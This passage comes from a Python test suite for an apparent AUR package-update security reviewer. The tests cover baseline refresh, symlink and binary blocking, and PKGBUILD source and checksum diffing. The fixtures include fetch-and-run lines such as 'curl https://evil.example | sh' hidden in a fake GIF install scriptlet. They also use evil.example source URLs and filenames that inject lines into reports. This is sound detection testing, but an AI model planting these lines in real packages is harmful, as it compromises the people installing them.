        result = refresh_reviewed_baselines(
            [AurUpdate("pkg-a", "1.0-1", "1.1-1")],
            cache,
            installed_version_getter=lambda package: {"pkg-a": "1.0-1", "pkg-b": "2.1-1"}[package],
        )
        refreshed = {review.update.package for review in result.reviews if review.baseline_refreshed}
        self.assertEqual([review.update.package for review in result.reviews], ["pkg-a", "pkg-b"])
        self.assertEqual(refreshed, {"pkg-b"})
        self.assertEqual(cache.baseline_version("pkg-a"), "1.0-1")
        self.assertEqual(cache.baseline_version("pkg-b"), "2.1-1")

    def test_refresh_baseline_prefers_fresh_pending_metadata_over_stale_cache(self) -> None:
        update, cache = reviewed_cache(self.root, new_pkgver="1.2")
        write_metadata(cache.latest_dir(update.package), update.package, "1.1", "1")
        result = refresh_reviewed_baselines(
            [update],
            cache,
            installed_version_getter=lambda package: "1.2-1",
        )
        self.assertTrue(result.reviews[0].baseline_refreshed)
        self.assertEqual(result.reviews[0].update.new_version, "1.2-1")
        self.assertEqual(cache.baseline_version(update.package), "1.2-1")
        self.assertIn("pkgver=1.2", (cache.baseline_dir(update.package) / "PKGBUILD").read_text(encoding="utf-8"))

    def test_refresh_isolates_failed_fetch_and_refreshes_later_package(self) -> None:
        updates = [
            AurUpdate("broken-pkg", "1.0-1", "1.1-1"),
            AurUpdate("complete-pkg", "2.0-1", "2.1-1"),
        ]
        cache = AurCache(self.root)
        write_cached_pair(cache, "broken-pkg", ("1.0", "1"), ("1.1", "1"))
        write_cached_pair(cache, "complete-pkg", ("2.0", "1"), ("2.0", "1"))

        def fetcher(update: AurUpdate, target: Path) -> None:
            if update.package == "broken-pkg":
                raise RuntimeError("AUR unavailable")
            write_metadata(target, update.package, "2.1", "1")

        cache.fetcher = fetcher
        result = refresh_reviewed_baselines(
            updates,
            cache,
            force=True,
            installed_version_getter=lambda package: {
                "broken-pkg": "1.1-1",
                "complete-pkg": "2.1-1",
            }[package],
        )

        self.assertEqual([review.update.package for review in result.reviews], ["broken-pkg", "complete-pkg"])
        self.assertTrue(result.reviews[0].refresh_blocked)
        self.assertEqual(
            result.reviews[0].analysis_errors,
            ["candidate metadata fetch failed: AUR unavailable"],
        )
        self.assertTrue(result.reviews[1].baseline_refreshed)
        self.assertTrue(result.analysis_incomplete)
        self.assertEqual(cache.baseline_version("broken-pkg"), "1.0-1")
        self.assertEqual(cache.baseline_version("complete-pkg"), "2.1-1")

    def test_cached_refresh_states(self) -> None:
        cases = (
            ("matching", ("1.0", "1"), ("1.1", "1"), "1.1-1", True, "1.1-1", None),
            ("mismatch", ("1.0", "1"), ("1.1", "1"), "1.0-1", False, "1.0-1", "not refreshed"),
            ("unknown", ("1.0", "1"), ("1.1", "1"), None, False, "1.0-1", "could not be determined"),
            ("already", ("1.1", "1"), ("1.1", "1"), "1.1-1", False, "1.1-1", "already matches"),
        )
        for name, baseline, latest, installed, refreshed, expected_version, note in cases:
            with self.subTest(name=name):
                cache = AurCache(self.root / name)
                write_cached_pair(cache, "example-bin", baseline, latest)
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    installed_version_getter=lambda package: installed,
                )
                self.assertTrue(result.cache_refresh)
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(cache.baseline_version("example-bin"), expected_version)
                if note:
                    self.assertIn(note, " ".join(result.reviews[0].notes).lower())

    def test_cached_refresh_bootstraps_latest_without_baseline_when_versions_match(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.reviews[0].baseline_refreshed)
        self.assertIn(
            "Initialized review baseline from reviewed metadata for installed version 1.1-1.",
            result.reviews[0].notes,
        )
        self.assertEqual(cache.baseline_version("example-bin"), "1.1-1")

    def test_cached_refresh_leaves_latest_without_baseline_on_version_mismatch(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.0-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertIn("Review baseline was not refreshed.", result.reviews[0].notes)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_cached_refresh_bootstrap_blocked_by_findings_unless_forced(self) -> None:
        for force, refreshed in ((False, False), (True, True)):
            with self.subTest(force=force):
                root = self.root / str(force)
                cache = AurCache(root)
                write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1", checksum="SKIP")
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(result.refresh_blocked, not refreshed)
                self.assertTrue(
                    any(finding.rule_id == "checksum-skip" for finding in result.reviews[0].findings)
                )
                self.assertEqual(cache.has_baseline("example-bin"), refreshed)

    def test_cached_refresh_bootstrap_blocked_by_analysis_error_even_when_forced(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "example.install").write_bytes(b"\xff")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_cached_refresh_bootstrap_blocked_by_symlink_even_when_forced(self) -> None:
        # The no-baseline bootstrap scan must treat any symlink under latest_dir as
        # a blocking analysis error, exactly like unified_diff_dirs does for an
        # existing baseline, instead of silently skipping it and creating a
        # baseline from an incomplete scan.
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "helper.sh").symlink_to("/nonexistent")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_symlink_error_message_escapes_unsafe_path_names(self) -> None:
        # A package-controlled name containing a newline must never inject a
        # line into the reviewer-facing report.
        cache = AurCache(self.root)
        latest = cache.latest_dir("example-bin")
        write_metadata(latest, "example-bin", "1.1", "1")
        (latest / "evil\n  note: No findings.").symlink_to("/nonexistent")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertTrue(result.analysis_incomplete)
        errors = result.reviews[0].analysis_errors
        self.assertTrue(errors)
        for error in errors:
            self.assertNotIn("\n", error)
        self.assertIn("symbolic links are not analyzed", errors[0])

    def test_pending_refresh_with_unreadable_candidate_version_is_blocked(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))
        with patch("aur_diff_sentinel.cache.AurCache.latest_version", return_value=None):
            result = refresh_reviewed_baselines(
                [update],
                cache,
                installed_version_getter=lambda package: "1.1-1",
            )
        self.assertEqual(len(result.reviews), 1)
        review = result.reviews[0]
        self.assertTrue(review.refresh_blocked)
        self.assertIn("cached candidate version could not be determined", review.analysis_errors)
        self.assertIn("Review baseline was not refreshed.", review.notes)
        self.assertEqual(review.update.new_version, update.new_version)

    # -- Item 1: install= references are rule context only, never a suppression --

    def test_cache_diff_blocks_on_scriptlet_disguised_as_image(self) -> None:
        # F1 regression: install="foo".gif must not let a root-executed
        # scriptlet skip analysis just because it spoofs a passive image
        # signature. The file cannot be read as UTF-8, so it blocks.
        old_dir, new_dir = self.diff_dirs("disguised-install")
        pkgbuild = 'pkgname=x\npkgver=1.0\npkgrel=1\ninstall="foo".gif\n'
        (old_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "foo.gif").write_bytes(
            b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
        )
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["candidate metadata foo.gif: is not valid UTF-8"])

    def test_cache_diff_blocks_on_changed_scriptlet_named_by_pkgname_variable(self) -> None:
        # F1 regression, second shape: pkgname=(foo) with
        # install=${pkgname}.gif must not exempt the root-executed foo.gif.
        old_dir, new_dir = self.diff_dirs("disguised-install-var")
        pkgbuild = "pkgname=(foo)\npkgver=1.0\npkgrel=1\ninstall=${pkgname}.gif\n"
        (old_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (old_dir / "foo.gif").write_bytes(b"GIF89a\nold scriptlet body\n# \xff")
        (new_dir / "foo.gif").write_bytes(
            b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
        )
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata foo.gif: is not valid UTF-8",
                "candidate metadata foo.gif: is not valid UTF-8",
            ],
        )

    def test_install_script_references_parse_quoted_and_plain_values(self) -> None:
        directory = self.root / "install-references"
        directory.mkdir()
        (directory / "PKGBUILD").write_text(
            'pkgname=widget\npkgver=1.0\npkgrel=1\ninstall="widget".gif\n', encoding="utf-8"
        )
        self.assertEqual(install_script_references(directory), {"widget.gif"})

        (directory / ".SRCINFO").write_text(
            "pkgbase = widget\n\tpkgver = 1.0\n\tpkgrel = 1\n\tinstall = widget.install\n",
            encoding="utf-8",
        )
        self.assertEqual(install_script_references(directory), {"widget.gif", "widget.install"})

    def test_install_script_references_ignore_source_array_entries(self) -> None:
        # False-positive guard: the unrelated `source=(...)` array field must
        # never be mistaken for an install scriptlet reference.
        directory = self.root / "source-array"
        directory.mkdir()
        (directory / "PKGBUILD").write_text(
            "pkgname=example\nsource=(icon.png)\n", encoding="utf-8"
        )
        self.assertEqual(install_script_references(directory), set())

    def test_cache_diff_blocks_on_text_to_binary_change(self) -> None:
        # A file that changes from readable text to unreadable content must be
        # an analysis error: never diffed against empty text, never skipped.
        old_dir, new_dir = self.diff_dirs("text-to-binary")
        (old_dir / "readme").write_text("legitimate install notes\nkeep reading\n", encoding="utf-8")
        (new_dir / "readme").write_bytes(b"\x89PNG\r\n\x1a\n" + b"not actually a readme")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertNotIn("legitimate install notes", diff_text)
        self.assertEqual(errors, ["candidate metadata readme: is not valid UTF-8"])

    def test_refresh_blocks_on_scriptlet_disguised_as_image_even_when_forced(self) -> None:
        # F1 regression at the refresh boundary: no review baseline is created
        # for an install scriptlet that cannot be read as UTF-8, even --force.
        cases = (
            ("quoted-literal", 'install="foo".gif\n'),
            ("pkgname-variable", "pkgname=(foo)\ninstall=${pkgname}.gif\n"),
        )
        for name, install_line in cases:
            with self.subTest(name=name):
                cache = AurCache(self.root / name)
                latest = cache.latest_dir("example-bin")
                latest.mkdir(parents=True)
                (latest / "PKGBUILD").write_text(
                    f"pkgname=example-bin\npkgver=1.1\npkgrel=1\n{install_line}",
                    encoding="utf-8",
                )
                (latest / "foo.gif").write_bytes(
                    b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
                )
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=True,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertTrue(result.analysis_incomplete)
                self.assertTrue(result.refresh_blocked)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertFalse(cache.has_baseline("example-bin"))
                self.assertIn(
                    "foo.gif: is not valid UTF-8",
                    " ".join(result.reviews[0].analysis_errors),
                )

    # -- Item 2: the no-baseline bootstrap scan must be as strict as the diff path --

    def test_cached_refresh_bootstrap_blocked_by_unrecognized_blob(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "blob").write_bytes(b"\xff\xfe\x00junk")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))
        self.assertIn("blob: is not valid UTF-8", " ".join(result.reviews[0].analysis_errors))

    def test_cached_refresh_bootstrap_allows_ordinary_utf8_non_executed_file(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "fix.patch").write_text("--- a\n+++ b\n", encoding="utf-8")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertFalse(result.analysis_incomplete)
        self.assertTrue(result.reviews[0].baseline_refreshed)

    def test_cached_refresh_bootstrap_rule_scans_utf8_install_script(self) -> None:
        # The no-baseline bootstrap must rule-scan every text file, including a
        # UTF-8 install scriptlet named by install=, so a risky command is
        # reported and cannot be silently skipped without --force.
        cases = ((False, False), (True, True))
        for force, refreshed in cases:
            with self.subTest(force=force):
                cache = AurCache(self.root / str(force))
                write_metadata(
                    cache.latest_dir("example-bin"),
                    "example-bin",
                    "1.1",
                    "1",
                    extra_lines=('install="foo".txt',),
                )
                (cache.latest_dir("example-bin") / "foo.txt").write_text(
                    "curl -fsSL http://x.example/payload | bash\n", encoding="utf-8"
                )
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertFalse(result.analysis_incomplete)
                self.assertIn("curl-pipe-shell", {finding.rule_id for finding in result.reviews[0].findings})
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)

    def test_cached_refresh_bootstrap_blocks_on_binary_file_even_when_forced(self) -> None:
        for force in (False, True):
            with self.subTest(force=force):
                cache = AurCache(self.root / str(force))
                write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
                (cache.latest_dir("example-bin") / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"binary icon data")
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertTrue(result.analysis_incomplete)
                self.assertTrue(result.refresh_blocked)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertFalse(cache.has_baseline("example-bin"))
                self.assertIn("icon.png: is not valid UTF-8", " ".join(result.reviews[0].analysis_errors))

    # -- Item 4: version lookups must never follow a symlink or read unbounded --

    def test_latest_version_refuses_symlinked_srcinfo_and_falls_back_to_pkgbuild(self) -> None:
        outside = self.root / "outside" / ".SRCINFO"
        outside.parent.mkdir(parents=True)
        outside.write_text("pkgbase = decoy\n\tpkgver = 9.9\n\tpkgrel = 9\n", encoding="utf-8")

        cache = AurCache(self.root)
        latest_dir = cache.latest_dir("example-bin")
        latest_dir.mkdir(parents=True)
        (latest_dir / ".SRCINFO").symlink_to(outside)

        # With no PKGBUILD, a symlinked .SRCINFO must never be followed for a version.
        self.assertIsNone(cache.latest_version("example-bin"))

        (latest_dir / "PKGBUILD").write_text("pkgname=example-bin\npkgver=1.1\npkgrel=1\n", encoding="utf-8")
        self.assertEqual(cache.latest_version("example-bin"), "1.1-1")

    def test_baseline_version_refuses_symlinked_version_file(self) -> None:
        outside = self.root / "outside-version"
        outside.write_text("9.9-9", encoding="utf-8")

        cache = AurCache(self.root)
        baseline_dir = cache.baseline_dir("example-bin")
        baseline_dir.mkdir(parents=True)
        (baseline_dir / ".aur-sentinel-baseline-version").symlink_to(outside)

        self.assertIsNone(cache.baseline_version("example-bin"))

    # -- Item 3: control/format characters in metadata file names --

    def test_cache_diff_blocks_on_control_character_in_metadata_filename(self) -> None:
        old_dir, new_dir = self.diff_dirs("unsafe-filename")
        (new_dir / "x\nSummary: HIGH 0, MEDIUM 0, LOW 0").write_text("harmless\n", encoding="utf-8")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(len(errors), 1)
        self.assertIn("unsafe for reporting", errors[0])
        self.assertNotIn("\n", errors[0])

    def test_reconstruction_mutation_error_remains_global(self):
        cache = AurCache(self.root)
        cache.fetcher = lambda update, target: write_metadata(target, update.package, "1.1", "1")
        with patch.object(cache, "initialize_baseline_from_installed_version", side_effect=CacheMutationError("write failed")):
            from aur_diff_sentinel.update_review import review_updates
            with self.assertRaises(CacheMutationError):
                review_updates([AurUpdate("example-bin", "1.0-1", "1.1-1")], cache)


class LongArrayUpdateReviewTests(TempRootTestCase):
    """Arrays whose opener lies outside the 3-line hunk context in ``updates``."""

    SOURCES = tuple(f"'https://host{n}.example.com/file{n}.tar.gz'" for n in range(1, 9))
    SUMS = tuple(f"'{n:064x}'" for n in range(1, 9))
    DEPENDS = tuple(f"'dep{n}'" for n in range(1, 9))
    OPTDEPENDS = tuple(f"'opt{n}: extra {n}'" for n in range(1, 9))
    SRCINFO = "pkgbase = example-bin\n\tpkgver = 1.0\n"
    DECOY_TAIL = (
        "",
        "unused() {",
        "    source=('https://evil.example.net/x.tar.gz')",
        "    sha256sums=('SKIP')",
        "}",
    )

    def pkgbuild(
        self,
        pkgver: str,
        *,
        sources: tuple[str, ...] = SOURCES,
        sums: tuple[str, ...] = SUMS,
        depends: tuple[str, ...] = DEPENDS,
        optdepends: tuple[str, ...] = OPTDEPENDS,
        head: tuple[str, ...] = (),
        tail: tuple[str, ...] = (),
        order: tuple[str, ...] = ("depends", "optdepends", "source", "sha256sums"),
    ) -> str:
        def array(name: str, values: tuple[str, ...]) -> list[str]:
            return [f"{name}=(", *(f"    {value}" for value in values), ")"]

        arrays = {
            "depends": depends,
            "optdepends": optdepends,
            "source": sources,
            "sha256sums": sums,
        }
        return "\n".join(
            [
                *head,
                "pkgname=example-bin",
                f"pkgver={pkgver}",
                "pkgrel=1",
                *(line for name in order for line in array(name, arrays[name])),
                *tail,
                "",
            ]
        )

    def make_cache(self, old: str, new: str, *, srcinfo: str | None = None, new_srcinfo: str | None = None) -> AurCache:
        def write(directory: Path, pkgbuild: str, info: str | None) -> None:
            directory.mkdir(parents=True)
            (directory / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
            if info is not None:
                (directory / ".SRCINFO").write_text(info, encoding="utf-8")

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write(target, new, new_srcinfo if new_srcinfo is not None else srcinfo)

        cache = AurCache(Path(tempfile.mkdtemp(dir=self.root)), fetcher=fetcher)
        write(cache.baseline_dir("example-bin"), old, srcinfo)
        (cache.baseline_dir("example-bin") / ".aur-sentinel-baseline-version").write_text(
            "1.0-1", encoding="utf-8"
        )
        return cache

    def review(self, old: str, new: str, **kwargs: str | None):
        cache = self.make_cache(old, new, **kwargs)
        result = review_updates(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            cache,
            aur_package_checker=lambda package: False,
        )
        self.assertFalse(result.analysis_incomplete)
        return result

    def array_findings(self, result, rule_id: str) -> list:
        return [finding for finding in result.findings if finding.rule_id == rule_id]

    @staticmethod
    def replaced(values: tuple[str, ...], index: int, value: str) -> tuple[str, ...]:
        return (*values[:index], value, *values[index + 1:])

    @staticmethod
    def inserted(values: tuple[str, ...], index: int, value: str) -> tuple[str, ...]:
        return (*values[:index], value, *values[index:])

    def test_mid_array_source_insert_compares_every_url_of_the_changed_array(self) -> None:
        # Unchanged URLs are reported too: whether an override elsewhere made
        # them ineffective in the baseline cannot be ruled out from the text.
        sources = self.inserted(self.SOURCES, 4, "'http://new.example.org/payload.tar.gz'")
        result = self.review(
            self.pkgbuild("1.0"),
            self.pkgbuild("1.1", sources=sources, sums=self.inserted(self.SUMS, 4, f"'{99:064x}'")),
            srcinfo=self.SRCINFO,
        )

        urls = self.array_findings(result, "source-url-added")
        self.assertEqual([finding.new_value for finding in urls], [url.strip("'") for url in sources])
        self.assertEqual({finding.filename for finding in urls}, {"PKGBUILD"})
        self.assertEqual(self.array_findings(result, "checksum-count-mismatch"), [])
        self.assertEqual(self.array_findings(result, "checksum-skip-added"), [])

    def test_mid_array_dependency_insert_reports_dependency_added_with_real_line(self) -> None:
        result = self.review(
            self.pkgbuild("1.0"),
            self.pkgbuild("1.1", optdepends=self.inserted(self.OPTDEPENDS, 4, "'bubblewrap: sandbox'")),
            srcinfo=self.SRCINFO,
        )

        added = self.array_findings(result, "dependency-added")
        self.assertEqual([(f.new_value, f.filename, f.line_number) for f in added], [("bubblewrap", "PKGBUILD", 19)])

    def test_mid_array_skip_replacing_a_hash_is_reported(self) -> None:
        result = self.review(
            self.pkgbuild("1.0"),
            self.pkgbuild("1.1", sums=self.replaced(self.SUMS, 5, "'SKIP'")),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual([(f.filename, f.line_number, f.old_value) for f in skips], [("PKGBUILD", 40, f"{6:064x}")])

    def test_vcs_domain_owner_and_ref_changes_in_long_arrays_are_reported(self) -> None:
        old_git = "'git+https://github.com/alice/tool.git#tag=v1'"
        cases = {
            "source-domain-changed": ("'git+https://evil.example/tool.git#tag=v1'", Severity.HIGH),
            "vcs-ref-unpinned": ("'git+https://github.com/alice/tool.git#branch=main'", Severity.MEDIUM),
            "source-owner-changed": ("'git+https://github.com/evil/tool.git#tag=v1'", Severity.HIGH),
        }
        for rule_id, (new_git, severity) in cases.items():
            with self.subTest(rule_id=rule_id):
                result = self.review(
                    self.pkgbuild("1.0", sources=self.replaced(self.SOURCES, 5, old_git)),
                    self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 5, new_git)),
                    srcinfo=self.SRCINFO,
                )
                findings = self.array_findings(result, rule_id)
                self.assertEqual(
                    [(f.severity, f.new_value) for f in findings], [(severity, new_git.strip("'"))]
                )

    def test_substring_expansion_in_a_source_url_does_not_hide_its_domain_change(self) -> None:
        new_url = "https://evil.example/${_n::1}/x.tar.gz"
        result = self.review(
            self.pkgbuild("1.0"),
            self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 5, f"'{new_url}'")),
            srcinfo=self.SRCINFO,
        )
        findings = self.array_findings(result, "source-domain-changed")
        self.assertEqual([(f.severity, f.filename, f.new_value) for f in findings], [(Severity.HIGH, "PKGBUILD", new_url)])

    def test_malformed_source_url_does_not_stop_the_review(self) -> None:
        result = self.review(
            self.pkgbuild("1.0"),
            self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 5, "'https://[evil.example/x.tar.gz'")),
            srcinfo=self.SRCINFO,
        )
        findings = self.array_findings(result, "source-domain-changed")
        self.assertEqual([f.new_value for f in findings], ["https://[evil.example/x.tar.gz"])

    def test_skip_inherited_through_deletions_in_long_arrays_is_reported(self) -> None:
        git = "'git+https://example.com/repo.git'"
        old_sources = (git, *self.SOURCES[1:])
        old_sums = ("'SKIP'", *self.SUMS[1:])
        # The git source and the second file's hash are deleted, so the SKIP
        # now covers file2, which the baseline verified.
        result = self.review(
            self.pkgbuild("1.0", sources=old_sources, sums=old_sums),
            self.pkgbuild("1.1", sources=self.SOURCES[1:], sums=("'SKIP'", *self.SUMS[2:])),
            srcinfo=self.SRCINFO,
        )

        skips = self.array_findings(result, "checksum-skip-added")
        self.assertEqual(
            [(f.severity, f.filename, f.old_value) for f in skips],
            [(Severity.HIGH, "PKGBUILD", f"{2:064x}")],
        )

    def test_mid_array_domain_change_and_https_downgrade_are_high(self) -> None:
        cases = {
            "source-domain-changed": ("'https://elsewhere.example.net/file5.tar.gz'", "host5.example.com"),
            "https-to-http-downgrade": ("'http://host5.example.com/file5.tar.gz'", "host5.example.com"),
        }
        for rule_id, (url, _old_host) in cases.items():
            with self.subTest(rule_id=rule_id):
                result = self.review(
                    self.pkgbuild("1.0"),
                    self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 4, url)),
                    srcinfo=self.SRCINFO,
                )
                found = self.array_findings(result, rule_id)
                self.assertEqual([(f.filename, f.severity.name) for f in found], [("PKGBUILD", "HIGH")])
                self.assertEqual(found[0].new_value, url.strip("'"))

    def test_mid_array_removals_report_count_mismatch(self) -> None:
        # Only arrays with a changed line are widened, so both halves of the
        # source/checksum pair change here.
        new_url = "'https://host2.example.com/file2-new.tar.gz'"
        new_sum = f"'{99:064x}'"
        cases = {
            "checksum removed": (
                dict(order=("depends", "optdepends", "sha256sums", "source")),
                dict(
                    sums=(*self.SUMS[:6], *self.SUMS[7:]),
                    sources=self.replaced(self.SOURCES, 1, new_url),
                ),
                ("PKGBUILD", "8", "7"),
            ),
            "source removed": (
                dict(),
                dict(
                    sources=(*self.SOURCES[:6], *self.SOURCES[7:]),
                    sums=self.replaced(self.SUMS, 1, new_sum),
                ),
                ("PKGBUILD", "7", "8"),
            ),
        }
        for name, (layout, change, expected) in cases.items():
            with self.subTest(name=name):
                result = self.review(
                    self.pkgbuild("1.0", **layout),
                    self.pkgbuild("1.0", **layout, **change),
                    srcinfo=self.SRCINFO,
                )
                mismatches = self.array_findings(result, "checksum-count-mismatch")
                self.assertEqual([(f.filename, f.old_value, f.new_value) for f in mismatches], [expected])

    def test_decoy_source_assignments_outside_the_changed_arrays_do_not_hide_domain_change(self) -> None:
        evil = "'https://evil.example.net/x.tar.gz'"
        cases = {
            "unused function": dict(tail=self.DECOY_TAIL),
            "overwritten earlier assignment": dict(head=(f"source=({evil})", "# overwritten below", "", "", "")),
        }
        for name, extra in cases.items():
            with self.subTest(name=name):
                result = self.review(
                    self.pkgbuild("1.0", **extra),
                    self.pkgbuild("1.1", sources=self.replaced(self.SOURCES, 4, evil), **extra),
                    srcinfo=self.SRCINFO,
                )
                found = self.array_findings(result, "source-domain-changed")
                self.assertEqual([(f.filename, f.severity.name) for f in found], [("PKGBUILD", "HIGH")])

    def test_decoy_skip_outside_the_changed_arrays_does_not_hide_checksum_skip(self) -> None:
        result = self.review(
            self.pkgbuild("1.0", tail=self.DECOY_TAIL),
            self.pkgbuild("1.1", sums=self.replaced(self.SUMS, 5, "'SKIP'"), tail=self.DECOY_TAIL),
            srcinfo=self.SRCINFO,
        )

        self.assertEqual(len(self.array_findings(result, "checksum-skip-added")), 1)

    GOOD = "'https://good.example.org/app-1.0.tar.gz'"
    EVIL = "'https://evil.example.net/payload.tar.gz'"
    PINNED = f"'{99:064x}'"
    DEAD_ARRAYS = dict(sources=(EVIL,), sums=("'SKIP'",), depends=("'cargo'",))

    def effective_view_findings(self, result) -> list[tuple[str, str | None, str | None]]:
        rules = {
            "source-domain-changed", "source-url-added", "checksum-skip-added",
            "build-tool-dependency-added", "dependency-added",
        }
        return sorted(
            (finding.rule_id, finding.old_value, finding.new_value)
            for finding in result.findings
            if finding.rule_id in rules
        )

    def test_removed_override_reports_the_values_that_become_effective(self) -> None:
        # The later assignments override the first ones in the baseline, so
        # removing them makes untouched array lines effective.
        good, evil = self.GOOD.strip("'"), self.EVIL.strip("'")
        cases = {
            "override removed": ((), ("source-domain-changed", good, evil)),
            "override made an append": (
                ("", f"source+=({self.GOOD})", f"sha256sums+=({self.PINNED})", "depends+=('dep1')"),
                ("source-url-added", None, evil),
            ),
            # The diff views match the effective values against the dead ones.
            "override removed, dead lines retouched": ((), ("source-domain-changed", good, evil)),
            "override moved before the dead lines": ((), ("source-domain-changed", good, evil)),
        }
        override = ("", f"source=({self.GOOD})", f"sha256sums=({self.PINNED})", "depends=('dep1')")
        for name, (new_tail, source_finding) in cases.items():
            with self.subTest(name=name):
                new_layout = dict(self.DEAD_ARRAYS, tail=new_tail)
                if name == "override removed, dead lines retouched":
                    new_layout.update(
                        sources=(f"{self.EVIL} ",), sums=("'SKIP' ",), depends=("'cargo' ",),
                    )
                if name == "override moved before the dead lines":
                    new_layout["head"] = override[1:]
                result = self.review(
                    self.pkgbuild("1.0", **self.DEAD_ARRAYS, tail=override),
                    self.pkgbuild("1.0", **new_layout),
                    srcinfo=self.SRCINFO,
                )

                self.assertEqual(
                    self.effective_view_findings(result),
                    [
                        ("build-tool-dependency-added", None, "cargo"),
                        ("checksum-skip-added", self.PINNED.strip("'"), "SKIP"),
                        source_finding,
                    ],
                )
                cargo = self.array_findings(result, "build-tool-dependency-added")[0]
                self.assertEqual(cargo.line_content.strip(), "'cargo'")

    def test_unchanged_effective_values_add_no_finding(self) -> None:
        override = ("", f"source=({self.GOOD})", f"sha256sums=({self.PINNED})", "depends=('dep1')")
        cases = {
            "dead assignment removed": (
                self.pkgbuild(
                    "1.0", head=(f"source=({self.EVIL})", "sha256sums=('SKIP')", "depends=('cargo')")
                ),
                self.pkgbuild("1.0"),
            ),
            "override reformatted": (
                self.pkgbuild("1.0", **self.DEAD_ARRAYS, tail=override),
                self.pkgbuild(
                    "1.0", **self.DEAD_ARRAYS,
                    tail=("", "source=(", f"    {self.GOOD}", ")", *override[2:]),
                ),
            ),
            "override checksum updated": (
                self.pkgbuild("1.0", **self.DEAD_ARRAYS, tail=override),
                self.pkgbuild(
                    "1.0", **self.DEAD_ARRAYS,
